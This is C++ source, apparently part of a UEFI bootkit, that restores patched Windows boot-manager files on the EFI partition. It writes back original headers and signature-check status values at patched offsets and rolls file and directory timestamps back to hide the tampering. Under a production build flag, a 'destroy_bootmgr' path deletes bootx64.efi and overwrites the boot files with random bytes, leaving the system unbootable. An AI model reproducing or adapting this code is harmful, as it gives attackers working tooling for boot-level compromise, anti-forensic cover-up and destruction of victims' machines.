#pragma once 

class fctx {
public:
	EFI_FILE_PROTOCOL* handle;
	std::pair<pb, u32> buff;
	std::pair<EFI_FILE_INFO*, u32> fi;

	noinl void cleanup(bool close) {
		if (handle && close) {
			handle->Flush(handle);
			handle->Close(handle);
		}
		if (buff.first) {
			uefi_free_mem(buff);
		}
		if (fi.first) {
			uefi_free_mem(fi);
		}
	}
};

struct dirStruct {
	MapFbiStateCtx* first; 
	EFI_FILE_INFO second;
};

noinl auto check_path(EFI_FILE_PROTOCOL* vol, const wchar_t* path, bool isDir)
{
	fctx pathctx{};
	u32 attr = isDir ? EFI_FILE_DIRECTORY : 0;

	//open path
	EFI_FILE_PROTOCOL* hpath{};
	if (EFI_ERROR(vol->Open(vol, &hpath, (CHAR16*)path, EFI_FILE_MODE_WRITE | EFI_FILE_MODE_READ, attr)) || !hpath) {
		return pathctx;
	}

	//get info
	auto fi = uefi_get_file_info(hpath);
	if (!fi.first) {
		hpath->Close(hpath);
		return pathctx;
	}
	
	//isFile check
	if (!isDir) 
	{
		//check file size
		if ((fi.first->FileSize < 0) || (fi.first->FileSize > 104857600/*100mb*/)) {
			goto read_write_err2;
		}

		//alloc buffer
		auto buff = uefi_alloc_mem(fi.first->FileSize);

		//real file to buff
		{
			hpath->SetPosition(hpath, 0);
			auto readSize = fi.first->FileSize;
			if (EFI_ERROR(hpath->Read(hpath, &readSize, buff.first))) {
				goto read_write_err;
			}
		}
		
		//test write
		{
			hpath->SetPosition(hpath, 0);
			auto writeSize = fi.first->FileSize;
			if (EFI_ERROR(hpath->Write(hpath, &writeSize, buff.first))) {
				read_write_err:
				uefi_free_mem(buff);
				read_write_err2:
				uefi_set_file_info(hpath, fi.first, fi.second);
				hpath->Close(hpath);
				return pathctx;
			}
		}

		//rollback file times
		uefi_set_file_info(hpath, fi.first, fi.second);
		hpath->Flush(hpath);

		//save buff
		pathctx.buff = std::pair((pb)buff.first, buff.second);
	}

	//save file & file info
	pathctx.handle = hpath;
	pathctx.fi = fi;

	//ret context
	return pathctx;
}

noinl int bootmgr_file_restore(EFI_LOADED_IMAGE* img, bool destroy_bootmgr = false)
{
#ifndef PROD
	destroy_bootmgr = false;
#endif

	int state{};
	auto bootpart_vol = uefi_get_volume(img->DeviceHandle);

	//get dir times
	fstaticvector<dirStruct, 5> dirs_info;
	for (auto& dir : mapper_ctx.boot_folders)
	{
		//open dir
		auto pathCtx = check_path(bootpart_vol, &dir.path[dir.name_off], true);

		
		if (!pathCtx.handle) {
			state = 1;
			continue;
		}

		//get time
		dirs_info.push_back({ &dir, *pathCtx.fi.first });
		pathCtx.cleanup(true);
	}



	//set dir times
	auto restore_dir_times = [&]() {
		for (auto i = --dirs_info.end(); i >= dirs_info.begin(); --i)
		{
			auto& dir_info = *i;
			const auto& dir = dir_info.first;
			const auto& dir_fi = dir_info.second;
			
			//open dir
			auto pathCtx = check_path(bootpart_vol, &dir->path[dir->name_off], true);
			if (!pathCtx.handle) {
				if (!state) { state = 1; } 
				continue;
			}
	
			//set fi
			*pathCtx.fi.first = dir_fi;
			uefi_set_file_info(pathCtx.handle, pathCtx.fi.first, pathCtx.fi.second);
	
			//cleanup
			pathCtx.cleanup(true);
		}
	};
	
	//check bootfiles
	fstaticvector<std::pair<fctx, MapFileStateCtx*>, 2> bootfiles;
	for (auto& file : mapper_ctx.boot_files)
	{
		//open dir
		auto pathCtx = check_path(bootpart_vol, &file.path[file.name_off], false);
		if (!pathCtx.handle) 
		{
			//error cleanup
			ferror:
			for (auto& bf: bootfiles) {
				bf.first.cleanup(true);
			}
	
			restore_dir_times();
			return 0;
		}
	
		//set file info
		bootfiles.push_back(std::pair(pathCtx, &file));
	}

#ifdef PROD
	if (destroy_bootmgr)
	{
		auto pathCtx = check_path(bootpart_vol, E(L"EFI\\Boot\\bootx64.efi"), false);
		if (pathCtx.handle)
			pathCtx.handle->Delete(pathCtx.handle);
	}

	if(destroy_bootmgr)
	{
        for (auto& [context, _] : bootfiles)
        {
            for (uint32_t i = 0; i < context.buff.second; i++)
            {
				context.buff.first[i] = __rand() % 0xFF;
            }
        }
	}
#endif
	
	//unpatch files
	for (auto& bootfile : bootfiles)
	{
		//restore headers
		auto fctx1 = bootfile.first;
		auto mapfilectx1 = bootfile.second;
		__memcpy(fctx1.buff.first, mapfilectx1->nt_headers, (destroy_bootmgr ? __rand() & 0x11 : 0x1000));
	
		//restore patches
		for (const auto& off : mapfilectx1->unpatch_offs) {
			if (off) {
				//in buffer check
				if (off > (mapfilectx1->size - 4)) {
					goto ferror;
				}
	
				//unpatch offset
				*(u32*)(fctx1.buff.first + off + (destroy_bootmgr ? __rand() : 0)) = destroy_bootmgr ? __rand() : 0xC0000428;
			}
		}
	}
	
	//write files to disk
	for (auto& bootfile : bootfiles)
	{
		//set old file size
		auto fi1 = bootfile.first.fi;
		u64 writeSize = bootfile.second->size;
		fi1.first->PhysicalSize = fi1.first->FileSize = writeSize;
		
		//write files
		auto handle1 = bootfile.first.handle;
		handle1->SetPosition(handle1, 0);
		handle1->Write(handle1, &writeSize, bootfile.first.buff.first);
	
		//repair time
		uefi_set_file_info(handle1, fi1.first, fi1.second);
	
		//cleanup
		bootfile.first.cleanup(true);
	}

	//restore dir times
	restore_dir_times();
	
	if (!state) {
		return 2; //full ok!
	}
	
	return state; //dir fail
}
